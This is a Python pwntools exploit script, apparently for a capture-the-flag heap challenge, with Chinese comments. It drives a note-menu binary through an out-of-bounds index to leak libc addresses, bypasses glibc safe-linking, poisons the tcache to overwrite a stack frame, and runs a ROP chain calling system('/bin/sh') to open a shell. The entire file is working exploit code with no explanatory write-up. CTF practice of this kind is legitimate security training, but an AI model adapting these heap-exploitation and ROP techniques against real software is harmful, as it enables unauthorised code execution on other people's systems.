#!/usr/bin/env python3
from pwn import *
import resource

context.clear(arch="amd64", os="linux")
context.log_level = "info"
context.terminal = ["tmux", "split-window", "-h"]

context.cache_dir = None    # 關閉舊的 ROP gadget cache

try:
    resource.setrlimit(
        resource.RLIMIT_CORE,
        (resource.RLIM_INFINITY, resource.RLIM_INFINITY),
    )
except (ValueError, OSError):
    pass



def add(idx, size):
    r.sendlineafter(b"Note > ", b"1")
    r.sendlineafter(b"Input Index > ", str(idx).encode())
    r.sendlineafter(b"Input Size > ", str(size).encode())
    r.recvuntil(b"[!] Success Allocate")


def delete(idx):
    r.sendlineafter(b"Note > ", b"3")
    r.sendlineafter(b"Input Index > ", str(idx).encode())


def edit(idx, data):
    r.sendlineafter(b"Note > ", b"2")
    r.sendlineafter(b"Input Index > ", str(idx).encode())
    r.sendlineafter(b"Input Content > ", data)


def show(idx=16):
    r.sendlineafter(b"Note > ", b"4")
    r.sendlineafter(b"Input Index > ", str(idx).encode())
    r.recvuntil(b"Content : ")
    return r.recvuntil(b"=============", drop=True, timeout=5)





# r = remote("chals1", 55000)
r = process("./chal")
gdb.attach(r)

# GIFT 
r.sendlineafter(b"Note > ", b"5")
r.recvuntil(b"[!] gift: ")
gift_addr = int(r.recvline().strip(), 16)
saved_RBP = gift_addr + 0x10
assert saved_RBP % 16 == 0

# SIZE_ARRAY[16] = NOTE_ARRAY[0] 
add(16, 0)
add(0, 0x100)


for index in range(1, 10):
    add(index, 0x100)

# 前 7 個: tcache，第 8 個: unsorted bin
for index in range(1, 9):
    delete(index)

# 第 8 個: unsorted bin
leak = show()
unsorted_fd = u64(leak[0x8a0:0x8a8])
unsorted_bk = u64(leak[0x8a8:0x8b0])

log.info(f"unsorted fd={unsorted_fd:#x}")
log.info(f"unsorted bk={unsorted_bk:#x}")
assert unsorted_fd == unsorted_bk


# libc base
UNSORTED_FD_OFFSET = 0x21ace0
libc_base = unsorted_fd - UNSORTED_FD_OFFSET
libc = ELF("/usr/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
libc.address = libc_base
log.info(f"libc base={libc_base:#x}")


# 清空 tcache list
for index in range(1, 8):
    add(index, 0x100)

# safe-linking
add(8, 0x100)
delete(8)                   # tcache list: 8
tcache_leak = u64(show()[0x8a0:0x8a8])
log.info(f"tcache_leak >> 12={tcache_leak:#x}")

# Tcache poisoning: tcache list：8 -> 1。
add(8, 0x100)
delete(1)
delete(8)

# chunk 8 的 tcache next 改成 saved_RBP
encoded_next = p64(saved_RBP ^ tcache_leak)
if b"\n" in encoded_next:
    raise RuntimeError("encoded stack target contains newline; rerun")

overflow = b"A" * 0x8a0 + encoded_next
edit(16, overflow)


# ROP 的指令
libc_rop = ELF("/usr/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
rop = ROP(libc_rop)
ret = libc_base + rop.find_gadget(["ret"]).address
pop_rdi = libc_base + rop.find_gadget(["pop rdi", "ret"]).address
exit_fn = libc.sym["_exit"]
system = libc.sym["system"]

log.info(f"ret={ret:#x}")
log.info(f"pop rdi; ret={pop_rdi:#x}")
log.info(f"_exit={exit_fn:#x}")
log.info(f"system={system:#x}")

# 取得 shell。
binsh_off = next(libc_rop.search(b"/bin/sh\x00"))
binsh = libc_base + binsh_off

chain = flat(
    0,          # fake saved RBP
    ret,        # stack alignment
    pop_rdi,
    binsh,
    system,
)

if b"\n" in chain:
    raise RuntimeError("ROP chain contains newline; rerun")


# 取 saved_RBP
add(8, 0x100)
add(10, 0x100)
edit(10, chain)


r.sendlineafter(b"Note > ", b"0")
r.interactive()